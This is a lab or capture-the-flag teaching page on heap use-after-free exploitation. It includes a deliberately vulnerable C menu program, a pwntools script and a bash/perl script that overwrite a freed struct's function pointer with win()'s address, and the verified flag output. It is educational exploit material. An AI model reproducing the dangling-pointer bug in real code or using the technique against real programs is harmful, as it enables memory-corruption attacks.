# Heap use-after-free (UAF)

> **Category:** PWN · Heap · **Difficulty:** Beginner → Intermediate · **Owner:** P3 · **Lab demo:** `solves/s09_use_after_free.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Heap double free (tcache dup)](../heap-double-free/README.md) · [Tcache poisoning (arbitrary allocation)](../tcache-poisoning/README.md) · [Heap overflow (adjacent chunk corruption)](../heap-overflow/README.md)
> **Practice first:** exercise P09 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A pointer is still used after its memory was freed. A new allocation of the same size gets the same chunk, so attacker data replaces the old object's fields (often a function pointer).
- **Objective:** Free the object, reallocate its chunk with controlled data, then trigger the stale use.
- **Concepts:** Chunk reuse by size, dangling pointers, function pointers in structs.
- **Typical difficulty:** Beginner → Intermediate; the entry point to heap exploitation.

## Recognition

- Menu programs (create / delete / edit / use).
- `free(p)` without `p = NULL` afterwards.
- A struct with a function pointer or a privilege field, and another allocation of the same size you control.

## Prerequisites

- glibc heap basics: `malloc(n)` returns a chunk of size `(n + 8)` rounded up to 16 (min 0x20) with an 8-byte size field before the user data. Freed small chunks go to the per-thread **tcache** (7 per size) as a singly linked list.
- Same request size → same tcache bin → most recently freed chunk comes back first (LIFO).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| pwndbg `heap` / `bins` / `vis_heap_chunks` | See chunks, tcache and fastbins live | `gdb ./chall` → break after free → `bins` |
| checksec | Which protections are on | `checksec --file=./chall` |
| objdump / Ghidra | Read vuln(): buffer size, input call, win() | `objdump -d -M intel ./chall \| less` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- Kali solutions build each payload with one `perl -e 'print pack("Q<", …)'` call: a payload split over several writes can be read in pieces by `read()`.

## Solving workflow

1. Map the menu to malloc/free calls and sizes (source or Ghidra).
2. Find an object that is used after free (function pointer, length, flag).
3. Allocate it, free it, then allocate something of the same chunk size with your data.
4. Trigger the stale use (call, print, check).

**If that fails:**
- Sizes differ → find another allocation path with the same size, or groom the heap.
- No win function → use the UAF for a leak first (print a freed chunk) and continue with tcache poisoning.

## Worked example (verified in the local lab)

Menu program: create user (struct with a `greet` function pointer + name, 32 bytes), delete user (pointer kept), write note (malloc(32)), greet.

Challenge files (`public/09/`): `09_use_after_free.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/09_use_after_free.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/09_use_after_free.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Use-after-free: delete frees the user struct but keeps the pointer; greet still calls through it.
   A note of the same size reuses the freed chunk, so its bytes become the function pointer. */
struct user { void (*greet)(struct user *); char name[24]; };      /* 32 bytes -> 0x30 chunk */
static struct user *u;
static char *note;
static void hello(struct user *x) { printf("Hello, %s!\n", x->name); }
void win(void) { print_flag(); }
int main(void) {
    setup();
    for (;;) {
        int c = 0;
        printf("1) create user  2) delete user  3) write note  4) greet  5) quit\n> ");
        if (scanf("%d%*c", &c) != 1) return 0;
        if (c == 1) { u = malloc(sizeof *u); u->greet = hello; printf("name: "); fgets(u->name, sizeof u->name, stdin); u->name[strcspn(u->name, "\n")] = 0; }
        else if (c == 2 && u) { free(u); puts("deleted"); }           /* BUG: u is not set to NULL */
        else if (c == 3) { note = malloc(32); printf("note: "); read(0, note, 32); }
        else if (c == 4 && u) { u->greet(u); }
        else if (c == 5) return 0;
    }
}
```
<!-- END lab-source src/09_use_after_free.c -->

<!-- BEGIN demo-code s09 -->
_File: `challenges/pwn/scripts/lab/solves/s09_use_after_free.py`_

```python
"""09 Use-after-free: free the user struct, allocate a note of the same size (it gets the same chunk),
write win's address where the function pointer was, then call greet through the dangling pointer."""
from common import start, step, show, done, find_flag, protections
from pwn import p64

elf, io = start("09")
show("protections", protections(elf))
show("win", hex(elf.symbols["win"]))
menu = lambda c: io.sendlineafter(b"> ", str(c).encode())
menu(1); io.sendlineafter(b"name: ", b"alice")
menu(4); show("greet before", io.recvline().strip())
step("Delete the user (pointer kept), then a 32-byte note reuses the same 0x30 chunk")
menu(2); io.recvline()
menu(3); io.sendafter(b"note: ", p64(elf.symbols["win"]) + b"\x00" * 24)
step("greet() now calls u->greet, which is the first 8 bytes of our note")
menu(4)
out = io.recvuntil(b"> ")
io.sendline(b"5")              # the "> " prompt was already read by recvuntil
show("output", out)
done(find_flag(out))
```
<!-- END demo-code s09 -->

Output of the verified run:

<!-- BEGIN demo-output s09 -->
```text
$ python3 solves/s09_use_after_free.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
    win: 0x40141a
    greet before: b'Hello, alice!'
[*] Delete the user (pointer kept), then a 32-byte note reuses the same 0x30 chunk
[*] greet() now calls u->greet, which is the first 8 bytes of our note
    output: b'FLAG{freed_but_not_forgotten}\n\n1) create user  2) delete user  3) write note  4) greet  5) quit\n> '
[+] FLAG: FLAG{freed_but_not_forgotten}
```
<!-- END demo-output s09 -->

**Why it works:** the user struct and the note are both 0x30 chunks; after `free`, malloc(32) returns the same chunk, so the note's first 8 bytes overwrite `greet`.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s09 -->
_File: `challenges/pwn/scripts/lab/solves/s09_use_after_free.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 09 Use-after-free from a Kali terminal: nm gives win(); the menu inputs go through a pipe, with short sleeps
# so each read() gets its own piece. The note's first 8 bytes become the freed user's function pointer.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=09; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
win=$(nm chall | awk '$3=="win"{print $1}'); echo "[*] win = 0x$win"
{ printf '1\nalice\n2\n3\n'; sleep 0.3; pk $win z:24; sleep 0.3; printf '4\n5\n'; } | ./chall | grep -a FLAG | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s09 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s09 -->
```text
$ bash solves/s09_use_after_free.sh
[*] win = 0x000000000040141a
> FLAG{freed_but_not_forgotten}
[+] FLAG: FLAG{freed_but_not_forgotten}
```
<!-- END demo-kali-output s09 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Different chunk size class (malloc(40) and malloc(32) are both 0x30, malloc(48) is 0x40).
- Other allocations in between (printf/scanf can allocate once at start).

### Advanced techniques and variations

- UAF read: print a freed chunk to leak heap or libc pointers (unsorted bin fd → main_arena).
- C++ objects: overwrite the vtable pointer.

## Quick reference

| Clue / situation | First action |
|---|---|
| delete without NULL + use later | Reallocate same size, then trigger the use |
